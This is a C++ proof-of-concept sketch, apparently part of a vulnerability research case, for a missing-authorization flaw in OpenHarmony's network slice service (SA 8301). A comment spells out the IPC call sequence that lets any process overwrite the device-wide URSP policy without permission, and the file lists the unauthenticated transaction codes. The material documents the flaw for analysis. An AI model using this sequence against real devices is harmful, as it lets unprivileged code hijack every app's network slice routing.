/* PoC sketch for netmanager_ext_networkslice_missing_authz (CWE-862).
 *
 * The service is an OpenHarmony SystemAbility (SA 8301, process netmanager,
 * libnetworkslice_manager.z.so).  Any process that can obtain the SA proxy may
 * call the seven NetworkSliceStub transactions directly: OnRemoteRequest only
 * compares the public interface descriptor
 *   OHOS.NetManagerStandard.INetworksliceService  (i_networkslice_service.h:28)
 * and dispatches through a table of bare member-function pointers; neither the
 * stub (networkslice_stub.cpp:32-67) nor NetworkSliceService
 * (networkslice_service.cpp:188) checks the caller.
 *
 * This file is the client side of the missing-authorization path.  It cannot be
 * built outside an OpenHarmony tree (needs libipc / libsamgr / the INetworkslice
 * interface headers); build it inside the tree, e.g. against the networkslice
 * innerkits:
 *   OHOS.NetManagerStandard.INetworksliceService + GetSystemAbility(8301)
 *
 * For a source-only case there is no runtime harness in this repo: the PoC is
 * the documented call sequence below.  See:
 *   - docs/analysis/netmanager_ext_networkslice_missing_authz_20261210.md
 *   - cases/netmanager_ext_networkslice_missing_authz/case.json
 *
 * The transaction that matters for impact is SET_NETWORKSLICE_UEPOLICY: the
 * parcel carries a uint8 buffer (0 < size <= 65535) that is decoded as URSP
 * (3GPP TS 24.526) and overwrites mUePolicyMap[plmn] for the whole device.
 */

#include <cstdint>
#include <cstdio>
#include <vector>

/* ---- the following includes exist in an OH source tree ---------------------
#include "if_system_ability_manager.h"
#include "iservice_registry.h"
#include "system_ability_definition.h"       // NETWORKSLICE_MANAGER_SYS_ABILITY_ID (8301)
#include "i_networkslice_service.h"          // OHOS.NetManagerStandard.INetworksliceService
#include "ipc_skeleton.h"
#include "message_parcel.h"
---------------------------------------------------------------------------- */

/* Transaction codes of NetworkSliceInterfaceCode (networkslice_ipc_interface_code.h).
 * The enum order is also the wire code: OnRemoteRequest looks up memberFuncMap_
 * by the raw uint32_t sent in the parcel header. */
enum NetworkSliceCode : uint32_t {
    SET_NETWORKSLICE_UEPOLICY = 0,       /* write URSP -> overwrite mUePolicyMap[plmn] */
    NETWORKSLICE_ALLOWEDNSSAI_RPT = 1,   /* inject allowed-NSSAI report */
    NETWORKSLICE_INIT_UEPOLICY = 2,      /* reset UE policy to initial state */
    NETWORKSLICE_EHPLMN_RPT = 3,         /* inject EHPLMN report */
    NETWORKSLICE_GETRSDBYDNN = 4,        /* read route selection descriptor */
    NETWORKSLICE_GETRSDBYNETCAP = 5,     /* read route selection descriptor */
    NETWORKSLICE_SETSASTATE = 6,         /* switch the slice capability on/off */
};

/* Minimal description of the call sequence to run inside an OH process:
 *
 *   auto samgr = OHOS::SystemAbilityManagerClient::GetInstance().GetSystemAbilityManager();
 *   auto remote = samgr->GetSystemAbility(8301);          // no caller check in samgr
 *   OHOS::MessageParcel data, reply;
 *   data.WriteInterfaceToken(u"OHOS.NetManagerStandard.INetworksliceService");
 *   data.WriteInt32(static_cast<int32_t>(ursp.size()));   // 0 < size <= 65535
 *   for (uint8_t b : ursp) { data.WriteUint8(b); }        // URSP bytes (3GPP TS 24.526)
 *   remote->SendRequest(SET_NETWORKSLICE_UEPOLICY, data, reply, OHOS::MessageOption());
 *
 * Expected: NETMANAGER_EXT_SUCCESS; the device-wide URSP policy is replaced, so
 * every app's slice/DNN selection is now attacker-controlled.  No permission
 * declaration and no user interaction is involved on the client side.
 */

int main(void)
{
    std::printf("case=netmanager_ext_networkslice_missing_authz (source-level PoC)\n");
    std::printf("descriptor: OHOS.NetManagerStandard.INetworksliceService (SA 8301)\n");
    std::printf("transactions: SET_NETWORKSLICE_UEPOLICY=0 INIT_UEPOLICY=2 SETSASTATE=6 "
                "(all unauthenticated in networkslice_stub.cpp:32-67)\n");
    std::printf("build inside an OH tree and send the parcel sequence documented above\n");
    return 0;
}
